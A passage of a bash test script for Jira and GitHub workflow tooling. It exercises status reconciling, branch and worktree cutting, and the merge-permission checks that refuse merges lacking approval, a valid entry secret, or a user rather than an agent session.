    SW_RP=ur SW_NAME=user-merge sweep "user.sh merge (a single repo, approved: merged, pinned to its head)" write state merge XX-5
    ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "Bee" XX-40; ctl issue XX-42 Subtask "Sea" XX-40; ctl links XX-42 XX-41
    rp "$MAIN" advance XX-40 --role assigner >/dev/null
    SW_RP=ur SW_NAME=user-merge sweep "user.sh relink --drop (the link removed in Jira, the dependent's state read after)" write link relink XX-42 --drop XX-41
    mkworld swumm app; ctl issue XX-5 Task "The fix"
    push_change app feature/XX-5-the-fix fix5.txt fix >/dev/null; ctl pr acme/app 11 feature/XX-5-the-fix development; sw_okd "$(tip app feature/XX-5-the-fix)"
    push_change parent feature/XX-5-the-fix root5.txt r >/dev/null; ctl pr acme/parent 4 feature/XX-5-the-fix development; sw_okd "$(tip parent feature/XX-5-the-fix)"
    SW_RP=ur SW_NAME=user-merge sweep "user.sh merge with a member (the member PR, the lander, the root's PR last)" write state merge XX-5
  fi
  if sw_on ci; then   # a head's checks, GitHub's filtered list short of its runs, and a check judged after the land (JSW-178)
    mkworld swci app; ctl issue XX-5 Task "The fix"; setenv JST_CI_REQUIRED "contracts.yml app:ci.yml"; setenv JST_CI_AFTER_LAND contracts.yml
    push_change parent development .github/workflows/contracts.yml "name: Contracts" >/dev/null
    push_change app feature/XX-5-the-fix fix5.txt fix >/dev/null; ctl pr acme/app 11 feature/XX-5-the-fix development; T11=$(tip app feature/XX-5-the-fix)
    sw_okd "$T11"; ctl run acme/app "$T11" ci.yml completed success; ctl set acme/app runs_count 1
    push_change parent feature/XX-5-the-fix root5.txt r >/dev/null; ctl pr acme/parent 4 feature/XX-5-the-fix development; T4=$(tip parent feature/XX-5-the-fix)
    sw_okd "$T4"; ctl run acme/parent "$T4" contracts.yml completed failure
    IGNORE_MEMBERS=app SW_NAME=ci sweep "next with a member open, the workspace's check red and after-land, its own list short (JSW-178)" read state next XX-5 --role reviewer
    ur "$MAIN" merge XX-5 >/dev/null   # the member merged, the lander's commit on the workspace's branch
    ctl run acme/parent "$(tip parent feature/XX-5-the-fix)" contracts.yml completed success; ctl set acme/parent runs_count 1
    IGNORE_MEMBERS=app SW_RP=ur SW_NAME=ci sweep "user.sh merge of the landing PR, its run only in GitHub's plain list (JSW-178)" write state merge XX-5
  fi
  if sw_on user-land; then   # user.sh land in a single repo under JST_STORY_QA_ON_REFRESH=hold (JSW-91, item 251)
    QWT=""; mkworld swul; ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; SBL=feature/XX-40-the-story
    setenv JST_QA required; setenv JST_STORY_QA_ON_REFRESH hold
    rp "$MAIN" advance XX-40 --role assigner >/dev/null
    push_change parent feature/XX-41-the-first root.txt first >/dev/null
    ctl pr acme/parent 41 feature/XX-41-the-first "$SBL"; sw_okd "$(tip parent feature/XX-41-the-first)"; ctl merge acme/parent 41 >/dev/null
    ctl status "$(tip parent "$SBL")" jsw/qa success "v1 passed · round 1 · run app:2"
    ctl pr acme/parent 30 "$SBL" development; sw_okd "$(tip parent "$SBL")"
    push_change parent development notes.txt "another issue's work" >/dev/null
    SW_RP=ur SW_NAME=user-land sweep "user.sh land in a single repo under hold (R5: refreshed, the landing hold taken: item 251)" write state land XX-40
    ur "$MAIN" land XX-40 >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
    (cd "$WT/worktree-XX-40" && cp "$MAIN/.jst/jira-sdlc-tools.local.env" .jst/ && JSW_RUN=640 bash "$P/repos.sh" record qa passed --role reviewer >/dev/null 2>&1)
    SW_RP=ur SW_NAME=user-land sweep "user.sh land in a single repo, QA passed again (the story merged, the hold released)" write state land XX-40
  fi
  if sw_on qa findings fixes; then   # XX-60, a workspace, JST_QA=required: XX-62's plan passed, a finding open (JSW-90)
    qa_world swq app; qsetenv JST_QA required
    qsetenv JST_CREATE_SETTLE 0   # a fixes feature's create recorded and never made is made again at once (as create's)
    (cd "$QWT" && JSW_RUN=700 bash "$P/repos.sh" record qa passed --plan XX-62 --role reviewer >/dev/null 2>&1)
    SWF=$( (cd "$QWT" && JSW_RUN=700 bash "$P/repos.sh" record finding XX-60 --text "the total is wrong" --role reviewer 2>/dev/null) | sed -n 's/^finding=\([0-9]*\) .*/\1/p')
    export JSW_RUN=701
    ! sw_on qa || SW_DIR=$QWT SW_NAME=qa sweep "record qa completing a round (the last plan's result: jsw/qa posted on each head)" write record record qa failed --plan XX-61 --role reviewer
    ! sw_on qa || SW_RP=rq SW_NAME=qa sweep "record qa override (jsw/qa on each head, the reason on the story)" write record record qa override XX-60 --reason "a staging account is missing" --role reviewer
    ! sw_on qa || SW_NAME=qa sweep "refresh --qa again (the user's QA again recorded on the story's heads)" write result refresh XX-60 --qa again --role executor
    ! sw_on findings || SW_DIR=$QWT SW_NAME=findings sweep "record finding (a comment on the story)" write finding record finding XX-60 --text "the header overlaps the menu" --role reviewer
    ! sw_on findings || SW_RP=rq SW_NAME=findings sweep "dismiss (the user's, on the story)" write dismissed dismiss XX-60 --finding "$SWF" --reason "not this story's" --role reviewer
    if sw_on fixes; then
      (cd "$QWT" && bash "$P/repos.sh" record qa failed --plan XX-61 --role reviewer >/dev/null 2>&1)
      SW_RP=rq SW_NAME=fixes sweep "fixes (a failed round's fixes feature, its findings taken)" write fixes fixes XX-60 --role assigner
      SWF2=$( (cd "$QWT" && bash "$P/repos.sh" record finding XX-60 --text "the footer is cut off" --role reviewer 2>/dev/null) | sed -n 's/^finding=\([0-9]*\) .*/\1/p')
      rq "$MAIN" fixes XX-60 --leave-out "$SWF2" --role assigner >/dev/null   # part 1, healthy: the first finding
      SW_RP=rq SW_NAME=fixes sweep "fixes --part 2 (a later part of a confirmed round, the findings part 1 left)" write fixes fixes XX-60 --part 2 --role assigner
    fi
    unset JSW_RUN
  fi
  if sw_on create; then    # a single repo: the story conflicts with development: its refresh feature, once
    mkworld swc; setenv JST_CREATE_SETTLE 0   # a create recorded and never made is made again at once (5b tests the wait)
    ctl issue XX-80 Story "Solo"; ctl issue XX-81 Subtask "Only piece" XX-80
    rp "$MAIN" advance XX-80 --role assigner >/dev/null
    push_change parent feature/XX-81-only-piece core/models.py story >/dev/null
    ctl pr acme/parent 81 feature/XX-81-only-piece feature/XX-80-solo; ctl merge acme/parent 81 >/dev/null
    push_change parent development core/models.py "dev again" >/dev/null
    SW_NAME=create sweep "refresh creating a refresh feature" write result refresh XX-80 --role executor
  fi
}
if [ -n "$SWEEP" ]; then
  echo "9. the failure sweep: each git, GitHub and Jira call failing in turn${SWEEP_ONLY:+ ($SWEEP_ONLY)}"
  sweep_all
  # A sweep asked for that didn't run proved nothing (JSW-112, as check-repos.sh's): every declared case of each name
  # swept is reached exactly once, and nothing undeclared is.
  while IFS= read -r c; do
    sw_on "${c%%: *}" || continue
    k=$(printf '%s' "$REACHED" | grep -cxF "$c")
    case "$k" in
      1) ;;
      0) no "sweep: $c: declared, never reached (its line sits in no block sw_on takes for ${c%%: *}, or is gone)" ;;
      *) no "sweep: $c: reached $k times (a label names one case: give each line its own)" ;;
    esac
  done <<< "$SWEEP_CASES"
  while IFS= read -r r; do
    [ -z "$r" ] || printf '%s\n' "$SWEEP_CASES" | grep -qxF "$r" || no "sweep: $r: reached, never declared (add it to SWEEP_CASES)"
  done <<< "$REACHED"
  echo
  echo "check-machine: $PASS passed, $FAIL failed"
  [ "$FAIL" -eq 0 ]; exit
fi
# What CI sweeps (validator.yml's machine-sweep job, one per name) is every declared name, and nothing else (JSW-112).
is "validator.yml: the machine-sweep matrix sweeps the declared names ($SWEEP_NAMES)" \
  "$(sed -n 's/^ *- {sweep: \([a-z-]*\).*/\1/p' "$ROOT/.github/workflows/validator.yml" | sort -u | paste -sd' ' -)" \
  "$(printf '%s\n' $SWEEP_NAMES | sort | paste -sd' ' -)"

# --- 14. advance's Jira reconcile, notices and the user commands (JSW-91, stories-spec.md §9, §11; D7, D9, D12, D15, D16) --
# Defined here, run last (CHECK_MACHINE_ONLY=14 runs it alone, right here: a developer's loop, never CI's). Each scenario
# failed before its code, but D12's reads (JSW-86's) and the advance that ends a merged story's hold (JSW-90's).
section14() {
echo "14. advance's Jira reconcile and notices, D12's waits, an abandoned story, user.sh, the hold in every layout"
# us <dir> <user.sh args…> — user.sh, as the user runs it: stdout+stderr, then exit=
us()  { (cd "$1" && shift && bash "$P/user.sh" "$@"; echo "exit=$?") 2>&1; }
jst() { python3 -c "import json; print(json.load(open('$FAKE_STATE/jira.json'))['issues']['$1'].get('status', 'To Do'))"; }
nmoves() { python3 -c "import json; print(len(json.load(open('$FAKE_STATE/jira.json')).get('moves', [])))"; }
merges() { python3 -c "import json; print(' '.join(json.load(open('$FAKE_STATE/gh.json')).get('merges', [])))"; }
pr_state() { python3 -c "import json; print(next(p['state'] for p in json.load(open('$FAKE_STATE/gh.json'))['repos']['$1']['prs'] if p['number'] == $2))"; }
merge_of() { python3 -c "import json; print(next(p.get('merge_oid', '-') for p in json.load(open('$FAKE_STATE/gh.json'))['repos']['$1']['prs'] if p['number'] == $2)[:12])"; }
links_of() { python3 -c "import json; print(','.join(json.load(open('$FAKE_STATE/jira.json'))['issues']['$1'].get('blocked_by', [])) or '-')"; }
nx() { local k="$1" f; shift; OUT=$(rpo "$MAIN" next "$k" --role reviewer); [ $# -gt 0 ] || set -- state action who
       for f; do printf '%s\n' "$(field "$OUT" "$f")"; done | paste -sd' ' -; }
okd() { ctl status "$1" jsw/review success "v1 approved · reviewer · run app:1"; }
lab() { rp "$MAIN" land "$1" --role reviewer; }
adv() { rp "$MAIN" advance "$1" --role "${2:-executor}"; }
dids() { printf '%s\n' "$1" | grep '^did=jira' | paste -sd';' -; }
srow() { rpo "$MAIN" story "$1" --role reviewer | awk -F'\t' -v k="$2" '$1 == k { print $3, $6 }'; }
hold_of() { git --git-dir "$R/parent.git" log -1 --format=%B refs/jsw/lock/landing 2>/dev/null | sed -n 's/^hold=//p'; }
nlocks() { git --git-dir "$R/parent.git" for-each-ref refs/jsw/lock | wc -l | tr -d ' '; }

# --- D9: In Progress and In Review reconciled by advance: a crash between a step and its Jira move is repaired ----------
mkworld j1; ctl issue XX-7 Task "A single one"; B7=feature/XX-7-a-single-one
push_change parent "$B7" work.txt w >/dev/null
out=$(adv XX-7)
is "14. D9: a branch, no PR, Jira still To Do (the run pushed and stopped before its move): advance moves it In Progress" \
  "$(jst XX-7); $(dids "$out")" "In Progress; did=jira XX-7 To Do -> In Progress"
ctl pr acme/parent 31 "$B7" development
out=$(adv XX-7)
is "  …its PR open, Jira In Progress (a crash before In Review): In Review" "$(jst XX-7); $(dids "$out")" "In Review; did=jira XX-7 In Progress -> In Review"
out=$(adv XX-7)
is "  …again: nothing to move" "$(dids "$out")-$(nmoves)" "-2"
ctl status "$(tip parent "$B7")" jsw/review failure "v1 changes requested · reviewer · run app:5"
out=$(adv XX-7)
is "  …changes requested, Jira In Review (the reviewer recorded, then stopped): back to In Progress" "$(jst XX-7); $(dids "$out")" "In Progress; did=jira XX-7 In Review -> In Progress"
push_change parent "$B7" work.txt w2 >/dev/null; okd "$(tip parent "$B7")"
out=$(adv XX-7)
is "  …approved on its new head: In Review" "$(jst XX-7); $(dids "$out")" "In Review; did=jira XX-7 In Progress -> In Review"
ctl jset stale_status '{"XX-7": "In Progress"}'
out=$(adv XX-7)
is "  …Jira's search not caught up with that move: nothing moved again, nothing said" \
  "$(jst XX-7) $(nmoves); $(dids "$out"); $(printf '%s\n' "$out" | grep -c 'jira XX-7')" "In Review 4; ; 0"
ctl jset stale_status '{}'
ctl jstatus XX-7 "In Progress"
ctl jset search_fails true; out=$(adv XX-7); ctl jset search_fails false
is "  …a Jira read that fails: unknown (exit 4), nothing moved" "$(jst XX-7) $(nmoves) $(field "$out" exit)" "In Progress 4 4"
ctl set acme/parent errors boom; out=$(adv XX-7); ctl set acme/parent errors ""
is "  …a GitHub read with errors: unknown (exit 4), nothing moved (never backwards on a stale read)" "$(jst XX-7) $(nmoves) $(field "$out" exit)" "In Progress 4 4"
ctl jstatus XX-7 Blocked; out=$(adv XX-7)
is "  …a status of the team's own (not To Do, In Progress or In Review): left as it is" "$(jst XX-7) $(nmoves) $(dids "$out")" "Blocked 4 "
ctl jstatus XX-7 "In Review"; ctl merge acme/parent 31 >/dev/null
out=$(adv XX-7)
is "14. D9: merged: advance says it is ready for Done, and nothing moves it there" \
  "$(printf '%s\n' "$out" | grep '^notice='); $(jst XX-7) $(nmoves)" "notice=XX-7 ready-for-done; In Review 4"
ctl jstatus XX-7 Done; out=$(adv XX-7)
is "  …once the user moved it to Done: no notice, nothing moved" "$(printf '%s\n' "$out" | grep -c '^notice=') $(jst XX-7) $(nmoves)" "0 Done 4"
ctl issue XX-8 Task "Done early"; push_change parent feature/XX-8-done-early e.txt e >/dev/null
ctl pr acme/parent 32 feature/XX-8-done-early development; ctl jstatus XX-8 Done
out=$(adv XX-8)
is "  …an issue Done in Jira with its PR open: never moved out of Done" "$(jst XX-8) $(nmoves) $(dids "$out")" "Done 4 "

# --- repos.sh cut by the machine's answer (JSW-93: plan deleted, its readiness was cut's) -------------------------------
mkworld jc; ctl issue XX-40 Story "The story"; SB=feature/XX-40-the-story
ctl issue XX-41 Subtask "Bee" XX-40; ctl issue XX-42 Subtask "Sea" XX-40; ctl links XX-42 XX-41
out=$(rp "$MAIN" cut XX-41 --role assigner)
is "14. cut: a feature waits for its story's branch" "$(field "$out" error) $(field "$out" exit)" \
  "the story XX-40 has no branch on origin yet — repos.sh cut XX-40 cuts it 1"
out=$(rp "$MAIN" cut XX-40 --role assigner)
is "14. cut: the story's branch, from origin/development, no worktree" \
  "$(field "$out" cut) $(field "$out" branch) $(field "$out" base) [$(field "$out" worktree)] $(field "$out" exit)" "XX-40 $SB development [] 0"
out=$(rp "$MAIN" cut XX-40 --role assigner)
is "  …again: the story collecting, no worktree before every feature has merged" "$(field "$out" exit) $(field "$out" error | cut -c1-20)" "1 XX-40 is collecting "
out=$(rp "$MAIN" cut XX-42 --role assigner)
is "14. cut: a blocked feature is refused, naming its blocker (next reads blocked)" "$(field "$out" error) $(field "$out" exit)" \
  "XX-42 is blocked by XX-41 — cut it once they merge 1"
out=$(rp "$MAIN" cut XX-41 --role assigner)
is "14. cut: a ready feature: its branch from the story's, its worktree" \
  "$(field "$out" cut) $(field "$out" branch) $(field "$out" base) $(field "$out" worktree) $(field "$out" exit)" \
  "XX-41 feature/XX-41-bee $SB $WT/worktree-XX-41 0"
is "  …its worktree on it, cut from the story's tip, parentbranch the story's" \
  "$(git -C "$WT/worktree-XX-41" branch --show-current) $(git -C "$MAIN" config branch.feature/XX-41-bee.parentbranch) $([ "$(git -C "$WT/worktree-XX-41" rev-parse HEAD)" = "$(tip parent "$SB")" ] && echo at-tip)" \
  "feature/XX-41-bee $SB at-tip"
out=$(rp "$MAIN" cut XX-41 --role assigner)
is "  …again: idempotent, the same worktree" "$(field "$out" worktree) $(field "$out" exit)" "$WT/worktree-XX-41 0"
# The cases check-repos.sh's section 7 had (JSW-93 review, finding 4): a merged feature, the story's worktree once every
# feature merged, a merged story, a story under an Epic, and the worktree's place (a path with a space, a missing one).
cutmerge() {   # cutmerge <KEY> <branch> <n> — a commit on its branch, its PR into the story's branch approved and merged
  push_change parent "$2" "$1.txt" "$1" >/dev/null; ctl pr acme/parent "$3" "$2" "$SB"; okd "$(tip parent "$2")"; ctl merge acme/parent "$3" >/dev/null; }
cutmerge XX-41 feature/XX-41-bee 41
out=$(rp "$MAIN" cut XX-41 --role assigner)
is "14. cut: a merged feature is refused" "$(field "$out" error) $(field "$out" exit)" "XX-41 is merged into $SB — nothing to cut 1"
out=$(rp "$MAIN" cut XX-42 --role assigner); cutmerge XX-42 feature/XX-42-sea 42
is "  …its dependent, ready once it merged, cut and merged in turn" "$(field "$out" cut) $(field "$out" exit) $(nx XX-42 state)" "XX-42 0 merged"
out=$(rp "$MAIN" cut XX-40 --role assigner)
is "14. cut: the story's worktree, once every feature merged (on origin's story branch, parentbranch development)" \
  "$(field "$out" cut) $(field "$out" branch) $(field "$out" base) $(field "$out" worktree) $(field "$out" exit) $(git -C "$WT/worktree-XX-40" branch --show-current) $([ "$(git -C "$WT/worktree-XX-40" rev-parse HEAD)" = "$(tip parent "$SB")" ] && echo at-tip)" \
  "XX-40 $SB development $WT/worktree-XX-40 0 $SB at-tip"
ctl pr acme/parent 40 "$SB" development; okd "$(tip parent "$SB")"; ctl merge acme/parent 40 >/dev/null
out=$(rp "$MAIN" cut XX-40 --role assigner)
is "14. cut: a merged story is refused" "$(field "$out" error) $(field "$out" exit)" "XX-40 is merged — nothing to cut 1"
ctl issue XX-69 Epic "The epic"; ctl issue XX-70 Story "Under an epic" XX-69; ctl issue XX-71 Subtask "Its piece" XX-70
out=$(rp "$MAIN" cut XX-70 --role assigner)
is "14. cut: a story under an Epic: its branch from development, not the epic's" \
  "$(field "$out" cut) $(field "$out" branch) $(field "$out" base) $(field "$out" exit)" "XX-70 feature/XX-70-under-an-epic development 0"
out=$(rp "$MAIN" cut XX-71 --role assigner)
is "  …its feature, from the story's branch" "$(field "$out" branch) $(field "$out" base) $(field "$out" exit)" \
  "feature/XX-71-its-piece feature/XX-70-under-an-epic 0"
# finding 3: the worktree's path printed whole (it was parsed back out of advance's did= line, cut at a space), and a
# refusal's whole reason (it ran in $(…), where fail ended only the subshell: cut went on, exit 0, worktree=error=…)
ctl issue XX-72 Subtask "Spaced" XX-70; ctl issue XX-73 Subtask "Nowhere" XX-70
mkdir -p "$W/work trees"; setenv WORKTREES_DIR "$W/work trees"
out=$(rp "$MAIN" cut XX-72 --role assigner)
is "14. cut: WORKTREES_DIR with a space: the worktree's path whole, and the worktree there" \
  "$(field "$out" worktree) $(field "$out" exit) $(git -C "$W/work trees/worktree-XX-72" branch --show-current)" \
  "$W/work trees/worktree-XX-72 0 feature/XX-72-spaced"
setenv WORKTREES_DIR "$W/nowhere"
out=$(rp "$MAIN" cut XX-73 --role assigner)
is "14. cut: WORKTREES_DIR missing: refused with the whole reason, no worktree= line, exit 1" \
  "$(field "$out" error) [$(printf '%s\n' "$out" | grep -c '^worktree=')] $(field "$out" exit)" \
  "WORKTREES_DIR ($W/nowhere) doesn't exist — create it, then cut again [0] 1"
mkdir -p "$W/nowhere"; out=$(rp "$MAIN" cut XX-73 --role assigner)
is "  …created, cut again: the branch it pushed is used, the worktree added" "$(field "$out" worktree) $(field "$out" exit)" "$W/nowhere/worktree-XX-73 0"
setenv WORKTREES_DIR "$WT"

# --- a story: the story and its cut features In Progress; D12: Done with nothing merged holds the story and its dependents --
mkworld j2; ctl issue XX-40 Story "The story"; SB=feature/XX-40-the-story
ctl issue XX-41 Subtask "Bee" XX-40; ctl issue XX-42 Subtask "Sea" XX-40; ctl links XX-42 XX-41; ctl issue XX-43 Subtask "Ay" XX-40
out=$(adv XX-40 assigner)
is "14. D9 on a story: advance cuts it and its ready features, and moves the story and those In Progress; a blocked one stays To Do" \
  "$(jst XX-40) / $(jst XX-41) / $(jst XX-43) / $(jst XX-42)" "In Progress / In Progress / In Progress / To Do"
ctl jstatus XX-41 Done
out=$(rpo "$MAIN" story XX-40 --role reviewer)
is "14. D12: a feature Done in Jira with nothing merged: stopped done-not-merged, the story collecting, its wait naming it" \
  "$(field "$out" state); $(printf '%s\n' "$out" | grep '^waiting=' | paste -sd'|' -); $(srow XX-40 XX-41)" \
  "collecting; waiting=XX-41 Done in Jira, nothing merged; stopped done-not-merged"
is "  …its dependent stays blocked, naming it: the executor's guard exits 3" \
  "$(nx XX-42 state blocked_by) $(rp "$MAIN" next XX-42 --role executor | tail -1)" "blocked XX-41 exit=3"
out=$(adv XX-40 assigner)
is "  …advance cuts nothing for it and moves nothing out of Done" \
  "$(git --git-dir "$R/parent.git" branch --list 'feature/XX-42-*' | wc -l | tr -d ' ') $(jst XX-41) $(jst XX-42)" "0 Done To Do"
push_change parent feature/XX-43-ay a.txt a >/dev/null; ctl pr acme/parent 43 feature/XX-43-ay "$SB"; ctl close acme/parent 43
out=$(rpo "$MAIN" story XX-40 --role reviewer)
is "14. D12: a feature whose PR was closed: stopped closed-pr, the story's wait naming it" \
  "$(srow XX-40 XX-43); $(printf '%s\n' "$out" | grep '^waiting=XX-43')" "stopped closed-pr; waiting=XX-43 its PR was closed without merging"
ctl issue XX-41 Task "Bee"   # taken out of the story by the user (converted to a standalone issue)
out=$(rpo "$MAIN" story XX-40 --role reviewer)
is "14. D12: the feature taken out of the story: its dependent still blocked, naming it, until the link goes" \
  "$(srow XX-40 XX-42); $(printf '%s\n' "$out" | grep '^waiting=XX-42')" "blocked -; waiting=XX-42 depends on XX-41, which is not in the story"
out=$(us "$MAIN" relink XX-42 --drop XX-41)
is "14. user.sh relink --drop: the link removed in Jira, the dependent ready" \
  "$(field "$out" key) $(field "$out" link) $(field "$out" state) $(field "$out" exit) $(links_of XX-42)" "XX-42 dropped XX-41 ready 0 -"
contract_is user-commands relink "$(printf '%s\n' "$out" | sed 's/XX-42/XX-44/; s/XX-41/XX-50/')"
out=$(us "$MAIN" relink XX-42 --add XX-43)
is "  …relink --add: the link added, the dependent blocked again" "$(field "$out" link) $(field "$out" state) $(links_of XX-42)" "added XX-43 blocked XX-43"
out=$(us "$MAIN" relink XX-42 --add XX-43)
is "  …again: nothing new" "$(field "$out" link) $(field "$out" exit) $(links_of XX-42)" "added XX-43 0 XX-43"

# --- D15: an abandoned story reads closed without landing, once, and nothing waits on it --------------------------------
mkworld j3; ctl issue XX-50 Story "Gone story"; SB=feature/XX-50-gone-story
ctl issue XX-51 Subtask "Done part" XX-50; ctl issue XX-52 Subtask "Open part" XX-50
adv XX-50 assigner >/dev/null
push_change parent feature/XX-51-done-part d.txt d >/dev/null; ctl pr acme/parent 51 feature/XX-51-done-part "$SB"
okd "$(tip parent feature/XX-51-done-part)"; ctl merge acme/parent 51 >/dev/null
push_change parent feature/XX-52-open-part o.txt o >/dev/null; ctl pr acme/parent 52 feature/XX-52-open-part "$SB"
ctl pr acme/parent 50 "$SB" development
ctl close acme/parent 52; ctl close acme/parent 50; ctl jstatus XX-50 Done; ctl jstatus XX-51 Done; ctl jstatus XX-52 Done
out=$(rpo "$MAIN" story XX-50 --role reviewer)
is "14. D15: an abandoned story (its PRs closed, it and its sub-tasks Done): closed without landing, shown once, nothing waits" \
  "$(field "$out" state) $(field "$out" code); $(field "$(rpo "$MAIN" next XX-50 --role reviewer)" reason | cut -d: -f1); $(printf '%s\n' "$out" | grep -c '^waiting=')" \
  "stopped done-not-merged; closed without landing; 0"
M0=$(nmoves); out=$(adv XX-50 assigner)
is "  …advance does nothing on it: no cut, no move" "$(printf '%s\n' "$out" | grep -c '^did=') $(nmoves) $(field "$out" exit)" "0 $M0 0"

# --- user.sh: refused inside an app run; merge only what a jsw/review success covers, in order (D7) ----------------------
mkworld j4; ctl issue XX-5 Task "The fix"; B5=feature/XX-5-the-fix
push_change parent "$B5" fix.txt fix >/dev/null; ctl pr acme/parent 31 "$B5" development
out=$(JSW_RUN=9 us "$MAIN" merge XX-5)
is "14. user.sh inside an app run: refused, nothing merged" "$(field "$out" exit) $(merges)" "1 "
contract_is user-commands merge-in-app-run "$out"
H5=$(tip parent "$B5"); out=$(us "$MAIN" merge XX-5)
is "14. user.sh merge, the PR in review: refused, naming the head no jsw/review success covers" "$(field "$out" exit) $(merges)" "1 "
contract_is user-commands merge-not-covered "$(printf '%s\n' "$out" | sed "s/${H5:0:12}/456789abcdef/; s/acme\/parent#31/acme\/app#11/")"
out=$(rp "$MAIN" merge XX-5 --role reviewer)
is "14. repos.sh merge, not through user.sh: refused (the user's command)" "$(field "$out" exit) $(printf '%s\n' "$out" | grep -c 'user.sh merge') $(merges)" "2 1 "
okd "$H5"; out=$(us "$MAIN" merge XX-5)
is "14. user.sh merge, approved: merged, pinned to its head" "$(field "$out" state) $(field "$out" exit) $(merges)" "merged 0 acme/parent#31"
contract_is user-commands merge "$(printf '%s\n' "$out" | sed "s/$(merge_of acme/parent 31)/89abcdef0123/")"
out=$(us "$MAIN" merge XX-5)
is "  …again: merged already, nothing merged twice" "$(field "$out" state) $(field "$out" exit) $(printf '%s\n' "$out" | grep -c '^merged=') $(merges)" "merged 0 0 acme/parent#31"
ctl issue XX-6 Task "Pushed since"; push_change parent feature/XX-6-pushed-since p.txt p >/dev/null
ctl pr acme/parent 33 feature/XX-6-pushed-since development; okd "$(tip parent feature/XX-6-pushed-since)"
push_change parent feature/XX-6-pushed-since p.txt p2 >/dev/null
out=$(us "$MAIN" merge XX-6)
is "  …a push since the approval: refused, nothing merged" "$(field "$out" exit) $(pr_state acme/parent 33)" "1 OPEN"

# --- JSW-92: the app's confirmed entry (JSW_ENTRY=<id>, contracts/user-entry.txt): a user command runs only on an entry
# the app confirms is this command's, for this key, unused, and its own job's (jsw.sh entry check, the fake app at
# app.invalid). The landing's merge is one case of it. D16 holds. ------------------------------------------------------
# ue <dir> <entry id> <secret> <repos.sh args…> — repos.sh as the app's job runs it: no user.sh, no conversation
# (UE_CONV=<id>: called from that Claude Code conversation, as an agent's session would be)
ue() { local d="$1" id="$2" sec="$3"; shift 3
       (cd "$d" && env -u JSW_USER_SH -u JSW_RUN -u CLAUDE_CODE_SESSION_ID ${UE_CONV:+CLAUDE_CODE_SESSION_ID=$UE_CONV} \
          JSW_URL=http://app.invalid JSW_ENTRY="$id" JSW_ENTRY_SECRET="$sec" bash "$P/repos.sh" "$@"; echo "exit=$?") 2>&1; }
la() { ue "$MAIN" "$@"; }
mkworld j4l; ctl issue XX-5 Task "The fix"; B5=feature/XX-5-the-fix
push_change parent "$B5" fix.txt fix >/dev/null; ctl pr acme/parent 31 "$B5" development; okd "$(tip parent "$B5")"
ctl jstatus XX-5 "In Review"
ctl entry 7 XX-5 merge user s7; ctl entry 9 XX-6 merge policy s9
out=$(la 99 s7 merge XX-5 --role reviewer)
is "14. JSW-92: the app's landing, an entry the app doesn't know: refused, nothing read or merged" \
  "$(field "$out" exit) $(field "$out" error | grep -c 'unknown to the app') $(merges)" "1 1 "
contract_is user-entry merge-unknown "$(printf '%s\n' "$out" | grep -v '^repos:')"
out=$(la 9 s9 merge XX-5 --role reviewer)
is "  …another issue's entry: refused, nothing merged" "$(field "$out" exit) $(field "$out" error | grep -c "XX-6's, not XX-5's") $(merges)" "1 1 "
contract_is user-entry merge-other-key "$(printf '%s\n' "$out" | grep -v '^repos:')"
out=$(la 7 guessed merge XX-5 --role reviewer)
is "  …the live entry's id without its secret (a typed id): refused, nothing merged" "$(field "$out" exit) $(field "$out" error | grep -c "secret doesn't match") $(merges)" "1 1 "
contract_is user-entry merge-wrong-secret "$(printf '%s\n' "$out" | grep -v '^repos:')"
out=$(UE_CONV=c-1 la 7 s7 merge XX-5 --role reviewer)
is "  …from a conversation (an agent's session): refused by the app, nothing merged" "$(field "$out" exit) $(merges)" "1 "
contract_is user-entry merge-conversation "$(printf '%s\n' "$out" | grep -v '^repos:')"
out=$( (cd "$MAIN" && env -u JSW_USER_SH -u CLAUDE_CODE_SESSION_ID JSW_RUN=9 JSW_URL=http://app.invalid JSW_ENTRY=7 JSW_ENTRY_SECRET=s7 \
         bash "$P/repos.sh" merge XX-5 --role reviewer; echo "exit=$?") 2>&1)
is "  …inside an app run, with the live entry's id: refused before the app is asked, nothing merged" \
  "$(field "$out" exit) $(field "$out" error | grep -c 'inside an app run') $(merges)" "1 1 "
contract_is user-entry merge-in-app-run "$out"
out=$(la x s7 merge XX-5 --role reviewer)
is "  …JSW_ENTRY not an id: refused" "$(field "$out" exit) $(merges)" "1 "
out=$(la 7 s7 merge XX-5 --role reviewer)
is "14. JSW-92: the app's confirmed entry: merged, pinned to its head, the entry named, advance run at once (ready for Done)" \
  "$(field "$out" entry) $(field "$out" state) $(field "$out" exit) $(merges) $(printf '%s\n' "$out" | grep -c '^notice=XX-5 ready-for-done')" \
  "7 user merged 0 acme/parent#31 1"
is "  …the entry's secret unset once confirmed: no gh call after it saw JSW_ENTRY_SECRET" \
  "$(cat "$FAKE_STATE/secret-seen" 2>/dev/null | wc -l | tr -d ' ')" 0
contract_is repos-merge merge-landing "$(printf '%s\n' "$out" | grep -v '^repos:' | sed "s/$(merge_of acme/parent 31)/89abcdef0123/")"
out=$(la 7 s7 merge XX-5 --role reviewer)
is "  …the same entry again (used): refused, nothing read" "$(field "$out" exit) $(field "$out" error | grep -c 'was used')" "1 1"
contract_is user-entry merge-used "$(printf '%s\n' "$out" | grep -v '^repos:')"
# item 250: a story's QA hold refuses another issue's landing as it refuses user.sh merge: nothing merged, the story named
ctl issue XX-6 Task "Held"; push_change parent feature/XX-6-held h.txt h >/dev/null
ctl pr acme/parent 33 feature/XX-6-held development; okd "$(tip parent feature/XX-6-held)"; ctl entry 9 XX-6 merge policy s9
git --git-dir "$R/parent.git" update-ref refs/jsw/lock/landing "$(git --git-dir "$R/parent.git" commit-tree "$(git --git-dir "$R/parent.git" rev-parse 'development^{tree}')" -m "$(printf 'jsw lock landing\nholder=test\nsince=%s\nhold=XX-40\n' "$(date +%s)")")"
out=$(la 9 s9 merge XX-6 --role reviewer)
is "14. item 250: the app's landing of another issue under a story's QA hold: refused, nothing merged, the story named" \
  "$(field "$out" exit) $(printf '%s\n' "$out" | grep -c 'held for XX-40') $(pr_state acme/parent 33)" "1 1 OPEN"
contract_is repos-merge merge-held "$(printf '%s\n' "$out" | grep -v '^repos:' | sed 's/ since [0-9]*s ago / since 5s ago /')"
git --git-dir "$R/parent.git" update-ref -d refs/jsw/lock/landing
# the CI gate as a field: ci=pending names the PR and its head, so the app's CI wait never parses the reason
